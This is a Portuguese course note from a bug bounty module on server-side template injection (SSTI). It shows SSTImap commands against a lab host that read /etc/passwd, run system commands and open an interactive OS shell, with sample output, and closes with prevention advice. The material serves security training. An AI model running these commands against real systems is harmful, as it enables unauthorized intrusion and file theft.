---
tipo: curso
notion_id: 1c3b843c69aa818d9c4cefb1d39f0c02
fonte_url: https://app.notion.com/p/1c3b843c69aa818d9c4cefb1d39f0c02
titulo_original: SSTI Tools of the Trade & Preventing SSTI
caminho_original:
- GDS Defence
- Conteúdo
- Cursos
- Cursos
- Bug Bounty Course
- Bug Bounty Hunter Courses Notes
- Server-side Attacks
- Server-side Attack Notes
tags_originais:
- SSTI
ultima_edicao_origem: '2025-03-27T17:43:37.471Z'
tags:
- area/red-team-e-avaliacao-de-seguranca
- tipo/curso
- origem/gds-defence
- estudo/aula
- tema/seguranca-web
estado_importacao: completa
fonte_exportacao: 99 - Anexos/GDS Defence/Conteúdo/Cursos/Cursos/Bug Bounty Course/Bug Bounty Hunter Courses Notes/Server-side Attacks/Server-side Attack Notes/SSTI Tools of the Trade & Preventing SSTI 1c3b843c69aa818d9c4cefb1d39f0c02.md
cobertura_conteudo: completa
responsavel: gds_area_14
estado_pendencia: sem_pendencias_identificadas
pendencias: []
papel_estudo: aula
curso: Bug Bounty Course
modulo: Server-side Attacks
---
# SSTI Tools of the Trade & Preventing SSTI

[[14 - Red Team e avaliação de segurança/Cursos/Bug Bounty Course/00 - Curso - Bug Bounty Course#Server-side Attacks|Bug Bounty Course]]

Tags: SSTI
Página: 12

### Ferramentas e Prevenção para SSTI

Nesta seção, apresentaremos ferramentas que podem ajudar na identificação e exploração de vulnerabilidades SSTI. Além disso, exploraremos brevemente como prevenir essas vulnerabilidades.

### Ferramentas da Prática

A ferramenta mais popular para identificar e explorar vulnerabilidades SSTI é o **tplmap**. No entanto, o tplmap não é mais mantido e utiliza a versão obsoleta do Python 2. Portanto, usaremos a ferramenta mais moderna **SSTImap** para ajudar no processo de exploração de SSTI. Podemos executá-la após clonar o repositório e instalar as dependências necessárias:

```bash
Gabriel D@htb[/htb]$ git clone https://github.com/vladko312/SSTImap
Gabriel D@htb[/htb]$ cd SSTImap
Gabriel D@htb[/htb]$ pip3 install -r requirements.txt
Gabriel D@htb[/htb]$ python3 sstimap.p
```

A saída será algo como:

```yaml
    ╔══════╦══════╦═══════╗ ▀█▀
    ║ ╔════╣ ╔════╩══╗ ╔══╝═╗▀╔═
    ║ ╚════╣ ╚════╗ ║ ║ ║{║ _ __ ___ __ _ _ __
    ╚════╗ ╠════╗ ║ ║ ║ ║*║ | '_ ` _ \ / _` | '_ \
    ╔════╝ ╠════╝ ║ ║ ║ ║}║ | | | | | | (_| | |_) |
    ╚══════╩══════╝ ╚═╝ ╚╦╝ |_| |_| |_|\__,_| .__/
                             │ | |
                                                |_|
[*] Version: 1.2.0
[*] Author: @vladko312
[*] Based on Tplmap
[!] LEGAL DISCLAIMER: Usage of SSTImap for attacking targets without prior mutual consent is illegal.
It is the end user's responsibility to obey all applicable local, state, and federal laws.
Developers assume no liability and are not responsible for any misuse or damage caused by this program
[*] Loaded plugins by categories: languages: 5; engines: 17; legacy_engines: 2
[*] Loaded request body types: 4
[-] SSTImap requires target URL (-u, --url), URLs/forms file (--load-urls / --load-forms) or interactive mode (-i, --interactive)
```

Para identificar automaticamente quaisquer vulnerabilidades SSTI, bem como o motor de template usado pela aplicação web, fornecemos o URL alvo para o SSTImap:

```bash
Gabriel D@htb[/htb]$ python3 sstimap.py -u http://172.17.0.2/index.php?name=test
```

A saída pode ser:

```yaml
[+] SSTImap identified the following injection point:

  Query parameter: name
  Engine: Twig
  Injection: *
  Context: text
  OS: Linux
  Technique: render
  Capabilities:
    Shell command execution: ok
    Bind and reverse shell: ok
    File write: ok
    File read: ok
    Code evaluation: ok, php code
```

Como podemos ver, o SSTImap confirma a vulnerabilidade SSTI e identifica com sucesso o motor de template Twig. Ele também fornece capacidades que podemos usar durante a exploração. Por exemplo, podemos baixar um arquivo remoto para nossa máquina local usando a flag `-D`:

```bash
Gabriel D@htb[/htb]$ python3 sstimap.py -u http://172.17.0.2/index.php?name=test -D '/etc/passwd' './passwd'
```

```arduino
[+] File downloaded correctly
```

Além disso, podemos executar um comando do sistema usando a flag `-S`:

```bash
Gabriel D@htb[/htb]$ python3 sstimap.py -u http://172.17.0.2/index.php?name=test -S id
```

```kotlin
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

Alternativamente, podemos usar `--os-shell` para obter um shell interativo:

```bash
Gabriel D@htb[/htb]$ python3 sstimap.py -u http://172.17.0.2/index.php?name=test --os-shel
```

```kotlin
[+] Run commands on the operating system.
Linux $ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)

Linux $ whoami
www-data
```

### Prevenção

Para prevenir vulnerabilidades SSTI, devemos garantir que a entrada do usuário nunca seja alimentada diretamente na chamada à função de renderização do motor de template. Isso pode ser alcançado revisando cuidadosamente os diferentes caminhos do código e garantindo que a entrada do usuário nunca seja adicionada a um template antes da chamada à função de renderização.

Se uma aplicação web pretende permitir que usuários modifiquem templates existentes ou carreguem novos templates por motivos comerciais, é crucial implementar medidas de proteção adequadas para prevenir a tomada de controle do servidor web. Esse processo pode incluir a proteção do motor de template, removendo funções potencialmente perigosas que podem ser usadas para alcançar a execução remota de código do ambiente de execução. Remover funções perigosas impede que atacantes usem essas funções em seus payloads. No entanto, essa técnica é suscetível a contornos. Uma abordagem melhor seria separar o ambiente de execução no qual o motor de template opera completamente do servidor web, por exemplo, configurando um ambiente de execução separado, como um container Docker.
